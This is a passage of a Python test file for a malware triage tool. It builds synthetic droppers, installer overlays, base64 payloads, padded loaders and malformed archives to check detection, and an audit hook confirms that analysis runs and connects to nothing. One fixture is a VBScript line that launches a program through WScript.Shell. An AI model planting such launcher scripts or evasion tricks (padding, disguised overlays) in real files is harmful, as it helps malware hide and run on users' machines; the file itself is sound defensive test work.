    assert report.data["archive"]["embedded_programs"]["cut_short"] == 1
    assert any("cut short" in p for p in report.data["archive"]["parse_errors"])
    assert len(report.children) == 1


def test_a_carried_library_is_named_as_one(write):
    library = build_pe(sections=[(".text", SECTION_CODE, _quiet(0x2000))],
                       characteristics=0x2102)
    assert _members_opened(analyse(write("a.exe", _carrying(library)))) == \
        [("program 1.dll", _sha256_of(library))]


def test_the_key_is_not_in_the_report(write):
    report = analyse(write("a.exe", _carrying(_xor(_hot_program(), _XOR_KEYS[16]))))
    programs = report.data["embedded"]["programs"]
    assert set(programs[0]) == {"offset", "machine", "length", "key_bytes", "keeps_zeros"}
    assert programs[0]["length"] == len(_hot_program())


def test_a_carried_program_is_not_opened_when_recursion_is_off(write):
    report = analyse(write("a.exe", _carrying(_hot_program())),
                     config={**DEFAULT_CONFIG, "archive_recursion": False})
    assert report.children == [] and "embedded_program" in _pe_keys(report)


def test_a_certificate_past_the_end_does_not_lengthen_a_program():
    signed = build_pe(sections=[(".text", SECTION_CODE, _quiet(0x2000))],
                      certificate=build_signature(b"\x01" * 0x500))
    whole = image_length(signed, len(signed))
    assert whole == len(signed) > image_length(signed, len(signed) - 1)


def test_the_length_of_a_program_survives_headers_that_lie():
    whole = _hot_program()
    assert image_length(whole, len(whole)) == len(whole)
    for end in range(0, 0x200, 7):
        image_length(whole[:end], len(whole))
    rng = random.Random(5)
    for _ in range(300):
        mutated = bytearray(whole[:0x400])
        for _ in range(4):
            mutated[rng.randrange(0x3C, 0x400)] = rng.randrange(256)
        length = image_length(bytes(mutated), len(whole))
        assert length is None or length > 0


# v0.7.34: base64 that decodes to random data, and hot windows in a member.

from maltriage import encoded as encoded_module
from maltriage.encoded import EncodedDataExtractor


def _runs(data, chunk=65536, config=None):
    extractor = EncodedDataExtractor()
    config = {**DEFAULT_CONFIG, **(config or {})}
    extractor.begin(Path("x"), {"family": "pe"}, config)
    for at in range(0, len(data), chunk):
        extractor.feed(data[at:at + chunk])
    found = extractor.finish(Path("x"), {"family": "pe"}, config)
    return found, extractor.findings(found, config)


def _wrapped(text, width=76):
    return b"\r\n".join(text[i:i + width] for i in range(0, len(text), width))


_SECRET = random.Random(31).randbytes(6000)


@pytest.mark.parametrize("name,text", [
    ("plain", base64.b64encode(_SECRET)),
    ("wrapped", _wrapped(base64.b64encode(_SECRET))),
    ("wide", base64.b64encode(_SECRET).decode().encode("utf-16-le")),
])
def test_base64_of_random_data_is_found_however_it_is_written(name, text):
    for lead in (0x1001, 0x1002):
        found, findings = _runs(_quiet(lead) + b"\x00" + text + b"\x00" + _quiet(0x900))
        assert found["payloads"] == 1, name
        assert found["spans"][0]["offset"] in (lead, lead + 1)
        assert abs(found["largest_decoded_bytes"] - 6000) <= 3
        assert [f["severity"] for f in findings] == ["medium"]


def test_every_test_has_a_name_windows_can_hold(request):
    """pytest puts the name in an environment variable, capped at 32,767."""
    longest = max(len(item.nodeid.encode("unicode_escape")) for item in request.session.items)
    assert longest < 1000


def test_the_shortest_run_judged_is_found_wherever_it_lies():
    text = base64.b64encode(random.Random(32).randbytes(4200))
    for lead in range(1, 2400, 97):
        assert _runs(b"\x00" * lead + text + b"\x00" * 2000)[0]["payloads"] == 1


@pytest.mark.parametrize("name,data", [
    ("under the limit", random.Random(33).randbytes(4000)),
    ("under it, however many line breaks", random.Random(33).randbytes(4001)),
    ("text", _quiet(20000)),
    ("a picture", None),
])
def test_ordinary_base64_is_not_a_payload(name, data):
    if data is None:
        for size in (9000, 9001, 9002):     # each way base64 can end
            data = build_png(zlib.compress(random.Random(34).randbytes(size)))
            assert _runs(b"\x00" + base64.b64encode(data) + b"\x00")[0]["payloads"] == 0
        return
    text = _wrapped(base64.b64encode(data), 8 if len(data) == 4001 else 1 << 30)
    assert _runs(b"\x00" + text + b"\x00")[0]["payloads"] == 0


def test_a_picture_with_a_payload_after_it_is_not_taken_for_one():
    picture = build_png(zlib.compress(b"\x11" * 900))
    data = picture + random.Random(35).randbytes(9000)
    assert _runs(b"\x00" + base64.b64encode(data) + b"\x00")[0]["payloads"] == 1


def test_one_letter_is_not_base64():
    assert _runs(b"\x00" + b"A" * 20000 + b"\x00")[0]["payloads"] == 0


def test_a_run_across_blocks_is_one_run():
    block = encoded_module._BLOCK
    text = base64.b64encode(random.Random(37).randbytes(300_000))
    for start in (block - 200_000, block - 5000, block - 10, block, 2 * block - 5000):
        for chunk in (65536, block):
            found, _ = _runs(b"\x00" * start + text + b"\x00" * block, chunk)
            assert found["payloads"] == 1
            assert (found["spans"][0]["offset"], found["spans"][0]["length"]) == (start, len(text))


def test_a_picture_across_blocks_is_waited_for_whole():
    block = encoded_module._BLOCK
    text = base64.b64encode(build_png(zlib.compress(random.Random(42).randbytes(200_000))))
    assert _runs(b"\x00" * (block - 100_000) + text + b"\x00" * block)[0]["payloads"] == 0


def test_a_run_too_long_to_wait_for_is_still_one_run(monkeypatch):
    monkeypatch.setattr(encoded_module, "_MAX_RUN", 1 << 20)
    text = base64.b64encode(random.Random(38).randbytes(3_000_000))
    found, _ = _runs(b"\x00" * 5000 + text + b"\x00" * 5000)
    assert found["payloads"] == 1
    assert found["spans"][0] == {"offset": 5000, "length": len(text), "form": "base64",
                                 "decoded_bytes": found["largest_decoded_bytes"]}


def test_a_base64_payload_in_a_program_is_held(write):
    program = _carrying(base64.b64encode(random.Random(39).randbytes(32 * 1024)))
    assert _pe_keys(analyse(write("a.exe", program)))["encoded_data"]["severity"] == "medium"
    assert "encoded_data" not in _pe_keys(analyse(write("b.exe", _carrying(b""))))


def _warm_program():
    """A program hot only in its constants, which is `low` in its own right."""
    return build_pe(imports=DEMO_IMPORTS, sections=[
        (".text", SECTION_CODE, _quiet(0x40000)),
        (".rdata", SECTION_RDATA, _quiet(0x40000) + random.Random(40).randbytes(0x10000))])


def _with_overlay(overlay):
    return build_pe(imports=DEMO_IMPORTS, overlay=overlay,
                    sections=[(".text", SECTION_CODE, _quiet(0x40000))])


def test_a_hot_window_in_a_carried_program_is_judged_there(write):
    """A clean DLL kept after the last section held its host: its hot bytes
    are in its own constants, and in nobody's section of the outer file."""
    assert _pe_hotspot(analyse(write(
        "b.exe", _with_overlay(_warm_program() + b"\x00" * 64))))["severity"] == "low"
    report = analyse(write("a.exe", _with_overlay(_warm_program())))
    assert _pe_hotspot(report)["severity"] == "low"
    assert "carries" in _pe_hotspot(report)["detail"]
    assert report.data["entropy"]["hot_in_members"] > 0
    assert report.data["entropy"]["hot_outside_standard_sections"] == 0
    assert _pe_hotspot(report.children[0])["severity"] == "low"


def test_a_payload_beside_a_carried_program_is_still_the_hosts(write):
    payload = random.Random(41).randbytes(0x8000)
    # The last is a window's worth, which shares both its windows with others.
    for overlay in (_warm_program() + payload, payload + _warm_program(),
                    _warm_program() + payload[:8192]):
        assert _pe_hotspot(analyse(write("a.exe", _with_overlay(overlay))))["severity"] == "medium"


@pytest.mark.parametrize("config,depth", [
    ({"archive_recursion": False}, 0), ({}, DEFAULT_CONFIG["archive_max_depth"]),
    ({"archive_max_member_bytes": 0x20000}, 0), ({"archive_max_total_bytes": 0x20000}, 0)])
def test_a_program_that_will_not_be_opened_explains_nothing(write, config, depth):
    report = analyse(write("a.exe", _with_overlay(_warm_program())),
                     config={**DEFAULT_CONFIG, **config}, _depth=depth)
    assert _pe_hotspot(report)["severity"] == "medium"


# v0.7.35: an installer's data, told from a payload by its own structure.

from maltriage import installers as installers_module
from maltriage import zips as zips_module
from maltriage.resources import bytes_reader

_STUB = build_pe(imports=DEMO_IMPORTS)
_BLOB = random.Random(50).randbytes(100_000)


def _nsis_data(data, length=None):
    head = struct.pack("<I", 0) + b"\xef\xbe\xad\xdeNullsoftInst" + struct.pack(
        "<II", 512, len(data) + 28 if length is None else length)
    return head + data


def _inno_table(version, total, offsets, spoil=0):
    head = b"rDlPtS\xcd\xe6\xd7\x7b\x0b\x2a" + struct.pack("<I", version)
    program, first, second = offsets
    body = (struct.pack("<IIIIII", total, program, 9, 9, first, second) if version == 1
            else struct.pack("<qqIIqqI", total, program, 9, 9, first, second, 0))
    return head + body + struct.pack("<I", zlib.crc32(head + body) ^ spoil)


def _inno_setup(data, version=1, spoil=0, claim=None):
    """An Inno Setup program around `data`. The table is a resource, so where
    the data starts has to be known first: it does not move it."""
    def build(table):
        return build_pe(imports=DEMO_IMPORTS, overlay=data,
                        resources=[(10, b"another", 7), (10, table, 11111)])
    start = len(build(_inno_table(version, 0, (0, 0, 0)))) - len(data)
    return build(_inno_table(version, start + (len(data) if claim is None else claim),
                             (start, start + 9, start + 50), spoil))


def _burn_program(containers, between=b"", magic=0x00F14300, sizes=None, off=0):
    def build(stub, signature):
        section = struct.pack("<II16s6I", magic, 2, bytes(16), stub, 0, signature, len(between),
                              1, len(containers)) + struct.pack(
            f"<{len(containers)}I", *(sizes or [len(c) for c in containers]))
        return build_pe(imports=DEMO_IMPORTS, sections=[
            (".text", SECTION_CODE, _quiet(0x400)), (".wixburn", SECTION_RDATA, section)],
            overlay=containers[0] + between + b"".join(containers[1:]))
    stub = len(build(0, 0)) - sum(map(len, containers)) - len(between)
    return build(stub + off, stub + len(containers[0]) if between else 0)


def _seven_zip_data(data, spoil=0):
    rest = struct.pack("<QQI", len(data) - 20, 20, 0)
    return (b"7z\xbc\xaf\x27\x1c\x00\x04" + struct.pack("<I", zlib.crc32(rest) ^ spoil)
            + rest + data)


def _vint5(value):
    out = bytearray()
    while value > 0x7F:
        out.append(value & 0x7F | 0x80)
        value >>= 7
    return bytes(out) + bytes([value])


def _rar5_block(body):
    body = _vint5(len(body)) + body
    return struct.pack("<I", zlib.crc32(body)) + body


def _rar5_file(name, data, kind=2, extra=(), file_flags=4, flags=0, size=None, crc=None, packing=0):
    """A file kept as it is. `extra` is (type, content) for each record."""
    records = b"".join(_vint5(len(_vint5(t) + c)) + _vint5(t) + c for t, c in extra)
    raw = name.encode("utf-8")
    head = (_vint5(kind) + _vint5(2 | flags | bool(records)) + (_vint5(len(records)) if records else b"")
            + _vint5(len(data)) + _vint5(file_flags) + _vint5(len(data) if size is None else size)
            + _vint5(0) + (struct.pack("<I", zlib.crc32(data) if crc is None else crc) if file_flags & 4 else b"")
            + _vint5(packing) + _vint5(0) + _vint5(len(raw)) + raw + records)
    return _rar5_block(head) + data


def _rar5(blocks, end=True, volume=0):
    return (b"Rar!\x1a\x07\x01\x00" + _rar5_block(b"\x01\x00" + bytes([volume])) + b"".join(blocks)
            + (_rar5_block(b"\x05\x00\x00") if end else b""))


def _rar5_data(data, end=True, encrypted=False):
    if encrypted:
        return b"Rar!\x1a\x07\x01\x00" + _rar5_block(b"\x04\x00\x00") + data
    return _rar5([_rar5_file("a.bin", data)], end)


def _rar4_block(kind, flags, rest=b""):
    body = struct.pack("<BHH", kind, flags, 7 + len(rest)) + rest
    return struct.pack("<H", zlib.crc32(body) & 0xFFFF) + body


def _rar4_file(name, data, kind=0x74, flags=0x8000, method=0x30, version=29, size=None, attributes=0x20,
               tail=b"", system=2, crc=None):
    raw = name if isinstance(name, bytes) else name.encode("ascii")
    return _rar4_block(kind, flags, struct.pack(
        "<IIBIIBBHI", len(data), len(data) if size is None else size, system,
        zlib.crc32(data) if crc is None else crc, 0, version, method, len(raw), attributes) + raw + tail) + data


def _rar4(blocks, end=True, flags=0):
    return (b"Rar!\x1a\x07\x00" + _rar4_block(0x73, flags, bytes(6)) + b"".join(blocks)
            + (_rar4_block(0x7B, 0x4000) if end else b""))


def _rar4_data(data, end=True):
    return _rar4([_rar4_file("a.bin", data, version=29 if end else 20)], end)


def _shifted_zip(prefix):
    """A ZIP whose offsets count from the start of the program before it."""
    out = io.BytesIO(prefix)
    out.seek(0, 2)
    with zipfile.ZipFile(out, "a") as z:
        z.writestr("a.bin", _BLOB)
    return out.getvalue()


def _zip_data():
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        z.writestr("a.bin", _BLOB)
    return out.getvalue()


_INSTALLERS = {
    "nsis": lambda: _STUB + _nsis_data(_BLOB),
    "inno 1": lambda: _inno_setup(_BLOB, 1),
    "inno 2": lambda: _inno_setup(_BLOB, 2),
    "burn": lambda: _burn_program([build_cab([("a", _BLOB)])]),
    "burn, signed before its second container": lambda: _burn_program(
        [build_cab([("a", b"ui")]), build_cab([("b", _BLOB)])], between=bytes(range(64))),
    "7-zip": lambda: _STUB + _build_7z([("a", _BLOB)]),
    "7-zip after its settings": lambda: _STUB + b";!@Install@!UTF-8!\r\n" + _build_7z([("a", _BLOB)]),
    "rar 5": lambda: _STUB + _rar5_data(_BLOB),
    "rar 4": lambda: _STUB + _rar4_data(_BLOB),
    "rar 2, with no end block": lambda: _STUB + _rar4_data(_BLOB, end=False),
    "cabinet": lambda: _STUB + build_cab([("a", _BLOB)]),
    "zip": lambda: _STUB + _zip_data(),
    "zip counted from the program": lambda: _shifted_zip(_STUB),
    "pyinstaller": lambda: _STUB + build_pyinstaller([("a", "s", _BLOB, False)]),
    "program": lambda: _STUB + build_pe(imports=DEMO_IMPORTS, sections=[
        (".text", SECTION_CODE, _quiet(0x20000)), (".rdata", SECTION_RDATA, _BLOB)]),
}


@needs_pefile
@pytest.mark.parametrize("name", list(_INSTALLERS))
def test_an_installers_own_data_is_not_a_payload_and_what_follows_it_is(write, name):
    program = _INSTALLERS[name]()
    assert "unexplained_overlay" not in _pe_keys(analyse(write("a.exe", program)))
    # Past the end the format gives. RAR 2 has none to give.
    if name in ("rar 2, with no end block", "pyinstaller"):
        return
    report = analyse(write("b.exe", program + random.Random(51).randbytes(80_000)))
    assert _pe_keys(report)["unexplained_overlay"]["severity"] == "medium"
    first = report.data["pe"]["overlay"]["first_hot_offset"]
    if name.startswith("zip"):
        return      # its end record is out of reach, so none of it is explained
    assert abs(first - len(program)) < 8192


_PRETENDERS = {
    "nothing at all": lambda: _STUB + _BLOB,
    "nsis longer than the file": lambda: _STUB + _nsis_data(_BLOB, length=len(_BLOB) + 29),
    "nsis that claims little": lambda: _STUB + _nsis_data(_BLOB, length=600),
    "nsis signature later on": lambda: _STUB + _BLOB[:64] + _nsis_data(_BLOB),
    "inno with a wrong crc": lambda: _inno_setup(_BLOB, spoil=1),
    "inno past the end": lambda: _inno_setup(_BLOB, claim=len(_BLOB) + 1),
    "inno that claims little": lambda: _inno_setup(_BLOB, claim=600),
    "burn with another magic": lambda: _burn_program([_BLOB], magic=1),
    "burn around no cabinet": lambda: _burn_program([_BLOB]),
    "7-zip with a wrong crc": lambda: _STUB + _seven_zip_data(_BLOB, spoil=1),
    "7-zip cut short": lambda: _STUB + _seven_zip_data(_BLOB)[:-1],
    "rar 5 with no end": lambda: _STUB + _rar5_data(_BLOB, end=False),
    "rar 5 with encrypted headers": lambda: _STUB + _rar5_data(_BLOB, encrypted=True),
    "rar magic only": lambda: _STUB + b"Rar!\x1a\x07\x01\x00" + _BLOB,
    "cabinet magic only": lambda: _STUB + b"MSCF\x00\x00\x00\x00" + _BLOB,
    "zip magic only": lambda: _STUB + b"PK\x03\x04" + _BLOB,
}


@needs_pefile
@pytest.mark.parametrize("name", list(_PRETENDERS))
def test_what_only_looks_like_an_installers_data_is_held(write, name):
    found = _pe_keys(analyse(write("a.exe", _PRETENDERS[name]())))
    assert found["unexplained_overlay"]["severity"] == "medium"


@needs_pefile
def test_how_much_random_data_it_takes_and_that_padding_does_not_hide_it(write):
    limit = DEFAULT_CONFIG["pe_unexplained_overlay_bytes"]
    keys = lambda overlay, **kw: _pe_keys(analyse(write("a.exe", _STUB + overlay), **kw))
    assert "unexplained_overlay" in keys(_BLOB[:limit])
    assert "unexplained_overlay" not in keys(_BLOB[:limit - 4096])
    assert "unexplained_overlay" not in keys(_quiet(400_000))
    padded = b"".join(_BLOB[at:at + 16384] + bytes(65536) for at in range(0, 98304, 16384))
    assert "unexplained_overlay" in keys(padded)
    config = {**DEFAULT_CONFIG, "pe_unexplained_overlay_bytes": 1 << 20}
    assert "unexplained_overlay" not in keys(_BLOB, config=config)


@needs_pefile
def test_a_signature_after_the_payload_is_not_part_of_it(write):
    program = build_pe(imports=DEMO_IMPORTS, overlay=_BLOB,
                       certificate=build_signature(os.urandom(0x1800)))
    overlay = analyse(write("a.exe", program)).data["pe"]["overlay"]
    assert overlay["unexplained_bytes"] == len(_BLOB)


def test_the_recognisers_survive_anything():
    """Every length, offset and count in them comes from the file."""
    rng = random.Random(52)
    for name, build in _INSTALLERS.items():
        data = build()
        starts = [at for at in range(0, len(data), 0x200)][:12]
        for _ in range(40):
            spoiled = bytearray(data[:rng.randrange(len(data))] if rng.random() < .3 else data)
            for _ in range(rng.randrange(1, 9)):
                if spoiled:
                    at = min(len(spoiled) - 1, rng.choice(starts) + rng.randrange(96))
                    spoiled[at] = rng.choice((0, 0xFF, 0x7F, 0x80, rng.randrange(256)))
            start = rng.choice(starts)
            for kind, low, high in installers_module.explain(
                    bytes_reader(bytes(spoiled)), start, len(spoiled),
                    inno_table=bytes(spoiled[start:start + 64]),
                    burn_section=bytes(spoiled[start:start + 512])):
                assert start <= low <= high <= len(spoiled), (name, kind)


@pytest.mark.parametrize("name", ["gif", "icon", "png"])
def test_base64_of_a_picture_that_starts_a_letter_late_is_a_picture(name):
    """.NET writes a string's length before it, and the length can be a
    base64 letter, which shifts what the run decodes to."""
    noise = random.Random(53).randbytes(9000)
    png = build_png(zlib.compress(noise))
    blocks = b"".join(bytes([len(p)]) + p for p in
                      (noise[i:i + 255] for i in range(0, len(noise), 255)))
    data = {"png": png, "icon": build_ico([_quiet(0x428), png]),
            "gif": b"GIF89a" + struct.pack("<HHBBB", 90, 90, 0, 0, 0) + b"\x2c"
                   + struct.pack("<HHHHB", 0, 0, 90, 90, 0) + b"\x08" + blocks + b"\x00\x3b"}[name]
    for early in (b"", b"A", b"zQ", b"b0c"):
        assert _runs(b"\x00" + early + base64.b64encode(data) + b"\x00")[0]["payloads"] == 0


def test_an_icon_does_not_hide_what_its_frames_do_not_cover():
    noise = random.Random(54).randbytes(9000)
    icon = build_ico([_quiet(0x428), _quiet(0x428)])
    gap = bytearray(icon[:-0x428] + noise + icon[-0x428:])
    struct.pack_into("<I", gap, 6 + 16 + 12, len(gap) - 0x428)
    for data in (icon + noise, bytes(gap), build_ico([_quiet(0x428), noise])):
        assert _runs(b"\x00" + base64.b64encode(data) + b"\x00")[0]["payloads"] == 1


# v0.7.35: what a container's budget is spent on, and programs padded past a limit.

_HELD = build_pe(imports=DEMO_IMPORTS, sections=[
    (".text", SECTION_CODE, _quiet(0x400)), (".data", SECTION_DATA, random.Random(60).randbytes(0x4000))])


_CONTAINERS = {
    "zip": _zip_bytes, "tar": _tar_bytes, "cab": build_cab,
    "iso": lambda files: build_iso([(name, data, False) for name, data in files]),
    "resource": lambda files: build_pe(imports=DEMO_IMPORTS, resources=[(10, _zip_bytes(files))]),
    "pyinstaller": lambda files: _STUB + build_pyinstaller(
        [(name, "x", data, False) for name, data in files]),
}


@needs_pefile
@pytest.mark.parametrize("kind", list(_CONTAINERS))
@pytest.mark.parametrize("limit", ["archive_max_entries", "archive_max_total_bytes"])
def test_junk_in_front_does_not_use_up_the_budget(write, kind, limit):
    """1,500 text files before a dropper were all that was opened."""
    junk = [(f"{n}.txt", b"x" * 3000) for n in range(40)]
    config = {**DEFAULT_CONFIG, limit: {"archive_max_entries": 16,
                                        "archive_max_total_bytes": 60_000}[limit]}
    path = write("a.bin", _CONTAINERS[kind](junk + [("setup.exe", _HELD)]))
    report = analyse(path, config=config)
    assert report.data["archive"]["truncated"] is True
    assert report.data["archive"]["unopened_files"] == 0
    assert any(f["key"] == "section_entropy_high" for c in report.children for f in c.findings)
    # What the opened files hold is opened too, whatever is beside them.
    path = write("b.bin", _CONTAINERS[kind](junk + [("inner.zip", _zip_bytes([("a.exe", _HELD)]))]))
    inner = next(c for c in analyse(path, config=config).children
                 if c.data["filetype"]["family"] == "zip")
    assert any(f["key"] == "section_entropy_high" for f in inner.children[0].findings)


def test_a_container_the_budget_covers_is_opened_in_its_own_order(write):
    files = [("b.txt", b"b"), ("a.exe", b"MZ"), ("c.doc", b"c")]
    report = analyse(write("a.zip", _zip_bytes(files)))
    assert [c.path.split("!/")[1] for c in report.children] == ["b.txt", "a.exe", "c.doc"]
    assert not any(f["key"] == "archive_unopened_files" for f in report.findings)


@pytest.mark.parametrize("kind", ["zip", "tar", "cab", "iso"])
def test_what_could_run_and_was_not_opened_is_counted(write, kind):
    files = ([(f"{n}.exe", b"MZ" + bytes([n]) * 9) for n in range(9)]
             + [("a.txt", b"t"), ("b.dat", b"d"), ("c.doc", b"doc")])
    report = analyse(write("a.bin", _CONTAINERS[kind](files)),
                     config={**DEFAULT_CONFIG, "archive_max_entries": 6})
    found = next(f for f in report.findings if f["key"] == "archive_unopened_files")
    assert found["severity"] == "low"
    assert report.data["archive"]["unopened_files"] == 4        # three programs and the .doc
    assert len(report.children) == 6
    assert not any(key.startswith("_") for key in report.data["archive"])


def test_encrypted_files_are_not_counted_as_left_unopened(write):
    data = bytearray(_zip_bytes([(f"{n}.exe", b"MZ%d" % n) for n in range(8)]))
    for mark, at in ((b"PK\x03\x04", 6), (b"PK\x01\x02", 8)):
        for match in re.finditer(re.escape(mark), bytes(data)):
            data[match.start() + at] |= 1
    report = analyse(write("a.zip", bytes(data)),
                     config={**DEFAULT_CONFIG, "archive_max_listed_entries": 3})
    assert report.data["archive"]["truncated"] is True
    assert report.data["archive"]["unopened_files"] == 0


@needs_pefile
def test_a_program_padded_past_the_parse_limit_is_still_parsed(write):
    """Loaders are padded to hundreds of megabytes to be passed over."""
    path = write("a.exe", _HELD + bytes(1 << 20))
    config = {**DEFAULT_CONFIG, "max_parse_bytes": 1 << 19}
    report = analyse(path, config=config)
    assert "pe" not in report.errors
    assert _pe_keys(report)["section_entropy_high"]["severity"] == "medium"
    refused = analyse(path, config={**config, "pe_max_parse_bytes": 1 << 19})
    assert refused.errors["pe"].endswith("pe_max_parse_bytes=524288")


@needs_pefile
def test_the_overlay_is_read_for_a_bounded_number_of_bytes(write):
    path = write("a.exe", _STUB + bytes(1 << 20) + _BLOB)
    keys = lambda **kw: _pe_keys(analyse(path, config={**DEFAULT_CONFIG, **kw}))
    assert "unexplained_overlay" in keys()
    found = keys(pe_entropy_budget_bytes=1 << 19)
    assert "unexplained_overlay" not in found
    assert found["entropy_hotspot"]["severity"] == "medium"     # which reads all of it


_WATCHED: dict = {"on": False, "events": []}
_AUDITED = ("subprocess.Popen", "os.system", "os.exec", "os.posix_spawn", "os.spawn",
            "os.startfile", "os.fork", "os.forkpty", "pty.spawn", "ctypes.dlopen",
            "socket.__new__", "socket.connect", "socket.getaddrinfo", "urllib.Request")


def _watch(event, args):
    if _WATCHED["on"] and event in _AUDITED:
        _WATCHED["events"].append(event)
    if _WATCHED["on"] and event == "open" and args[1] and set(str(args[1])) & set("wax+"):
        _WATCHED["events"].append(("write", str(args[0])))


def test_nothing_is_run_no_connection_made_and_only_the_staging_folder_written(tmp_path):
    """The promise the tool is trusted on, asked of the interpreter itself."""
    samples, staging = tmp_path / "samples", tmp_path / "staging"
    samples.mkdir()
    staging.mkdir()
    held = [("setup.exe", _HELD), ("run.vbs", b'CreateObject("WScript.Shell").Run "calc"')]
    bodies = [_HELD, *(build() for build in _INSTALLERS.values()),
              *(build(held) for build in _CONTAINERS.values())]
    for number, body in enumerate(bodies):
        (samples / f"{number}.exe").write_bytes(body)
    analyse(samples / "0.exe")      # what is loaded once is loaded before
    sys.addaudithook(_watch)
    _WATCHED["on"] = True
    try:
        for path in sorted(samples.iterdir()):
            analyse(path, config={**DEFAULT_CONFIG, "archive_staging_dir": str(staging)})
    finally:
        _WATCHED["on"] = False
    written = [e[1] for e in _WATCHED["events"] if isinstance(e, tuple)]
    assert [e for e in _WATCHED["events"] if isinstance(e, str)] == []
    assert written and all(Path(name).is_relative_to(staging) for name in written)
    assert list(staging.iterdir()) == []


@pytest.mark.parametrize("kind", [zipfile.ZIP_BZIP2, zipfile.ZIP_LZMA])
def test_bzip2_and_lzma_members_are_read_whole_and_no_further(write, kind):
    body = random.Random(61).randbytes(200_000) + b"words " * 100_000
    report = analyse(write("a.zip", _zip_bytes([("a.bin", body)], kind)))
    assert report.children[0].data["hashes"]["sha256"] == hashlib.sha256(body).hexdigest()
    config = {**DEFAULT_CONFIG, "archive_max_member_bytes": 300_000}
    report = analyse(write("b.zip", _zip_bytes([("a.bin", body)], kind)), config=config)
    assert report.children[0].data["hashes"]["sha256"] == hashlib.sha256(
        body[:300_000]).hexdigest()
    assert report.data["archive"]["oversized_members"] == 1


def test_a_member_cannot_choose_how_much_memory_it_is_read_with(monkeypatch, write):
    """145 bytes asked for a 4 GiB dictionary."""
    asked = []
    real = zips_module.lzma.LZMADecompressor
    monkeypatch.setattr(zips_module.lzma, "LZMADecompressor", lambda *args, **kw: (
        asked.append(kw["filters"][0]["dict_size"]), real(*args, **kw))[1])
    body = b"hello world " * 50
    data = bytearray(_zip_bytes([("a.txt", body)], zipfile.ZIP_LZMA))
    struct.pack_into("<I", data, 30 + 5 + 5, 0xFFFFFFFF)
    report = analyse(write("a.zip", bytes(data)))
    assert asked == [DEFAULT_CONFIG["archive_max_member_bytes"] + 1]
    assert report.children[0].data["hashes"]["sha256"] == hashlib.sha256(body).hexdigest()


@pytest.mark.parametrize("spoil", [lambda d: d[:70], lambda d: d[:39] + b"\xff" + d[40:]])
def test_an_lzma_member_that_does_not_read_is_reported(write, spoil):
    data = _zip_bytes([("a.txt", b"hello world " * 500)], zipfile.ZIP_LZMA)
    end = data.index(b"PK\x01\x02")
    broken = spoil(data[:end])
    broken += bytes(end - len(broken)) + data[end:]
    report = analyse(write("a.zip", broken))
    assert report.data["archive"]["parse_errors"]


def test_a_tar_is_opened_as_a_tar_and_nothing_else(write):
    """A damaged one was tried as LZMA, its first name read as a header."""
    data = bytearray(_tar_bytes([("0.txt", b"x" * 600)]))
    data[148:156] = b"0000000\x00"
    report = analyse(write("a.tar", bytes(data)))
    assert report.data["filetype"]["family"] == "tar"
    assert not any("xz" in e or "gz" in e for e in report.data["archive"]["parse_errors"])
    assert report.data["archive"]["parse_errors"]


# v0.7.35: archives that do not hold together.

_TEXT = b"some text here " * 400


def _spoiled(files, change, method=zipfile.ZIP_DEFLATED):
    data = bytearray(_zip_bytes(files, method))
    return bytes(change(data) or data)


def _put(offset, value):
    def change(data):
        data[offset:offset + len(value)] = value
    return change


def _from_directory(name, at, value):
    """Overwrite a field of `name`'s entry in the directory."""
    def change(data):
        entry = data.rindex(b"PK\x01\x02", 0, data.rindex(name))
        data[entry + at:entry + at + len(value)] = value
    return change


def _drop_last_from_directory(data):
    entry, end = data.rindex(b"PK\x01\x02"), data.rindex(b"PK\x05\x06")
    kept = data[:entry] + data[end:]
    at = kept.rindex(b"PK\x05\x06")
    size = struct.unpack_from("<I", kept, at + 12)[0] - (end - entry)
    struct.pack_into("<HHI", kept, at + 8, 1, 1, size)
    return kept


_BOTH = [("a.txt", _TEXT), ("b.exe", _HELD)]
_STREAMED = 0x08


def _streamed(files):
    """A ZIP whose sizes follow the data, as one written to a pipe has."""
    class Pipe(io.RawIOBase):
        def __init__(self):
            self.data = bytearray()

        def writable(self):
            return True

        def write(self, piece):
            self.data += piece
            return len(piece)
    pipe = Pipe()
    with zipfile.ZipFile(pipe, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, body in files:
            archive.writestr(name, body)
    return bytes(pipe.data)


_BROKEN = {
    "zip, the first member's data": lambda: _spoiled(_BOTH, _put(35, b"\xff\xff\xff\xff")),
    "zip, the first checksum": lambda: _spoiled(_BOTH, _put(40, b"?"), zipfile.ZIP_STORED),
    "zip, a method nobody knows": lambda: _spoiled(_BOTH, _from_directory(b"a.txt", 10, b"\x63")),
    "zip, an offset to nothing": lambda: _spoiled(_BOTH, _from_directory(b"a.txt", 42, b"\x05")),
    "zip, two names for one file": lambda: _spoiled(_BOTH, _put(30, b"Z")),
    "zip, the dropper's checksum": lambda: _spoiled(_BOTH, _from_directory(b"b.exe", 16, b"\1\2")),
    "zip, the dropper's size": lambda: _spoiled(_BOTH, _from_directory(b"b.exe", 24, b"\1\0\0\0")),
    "zip, said to be encrypted": lambda: _spoiled(_BOTH, _from_directory(b"b.exe", 8, b"\1")),
    "zip, left out of the directory": lambda: _spoiled(_BOTH, _drop_last_from_directory),
    "zip, no directory": lambda: _spoiled(_BOTH, lambda d: d[:d.index(b"PK\x01\x02")]),
    "zip, no directory, sizes after": lambda: _streamed(_BOTH)[:-40],
    "zip, data after its end": lambda: _zip_bytes(_BOTH) + bytes(70_000),
    "zip joined to a zip": lambda: _zip_bytes(_BOTH[1:]) + _zip_bytes(_BOTH[:1]),
    "streamed zip joined to a zip": lambda: _streamed(_BOTH[1:]) + _zip_bytes(_BOTH[:1]),
    "tar, a header in the middle": lambda: _spoiled_tar(),
    "tar joined to a tar": lambda: _tar_bytes(_BOTH[:1]) + _tar_bytes(_BOTH[1:]),
    "tar cut short": lambda: _tar_bytes(_BOTH[1:] + [("c.txt", _TEXT * 4)])[:-12_000],
    "gzip, its checksum": lambda: gzip.compress(_HELD)[:-8] + bytes(8),
    "gzip cut short": lambda: gzip.compress(_HELD)[:-100],
    "gzip, data after it": lambda: gzip.compress(_HELD) + b"more",
    "gzip after an empty gzip": lambda: gzip.compress(b"") + gzip.compress(_HELD),
}


def _spoiled_tar():
    data = bytearray(_tar_bytes([("0.txt", _TEXT), *_BOTH]))
    data[512 + 6144 + 150] ^= 1
    return bytes(data)


@needs_pefile
@pytest.mark.parametrize("name", list(_BROKEN))
def test_one_bad_part_does_not_hide_the_rest_of_an_archive(write, name):
    """One changed byte in any member left the whole archive unopened."""
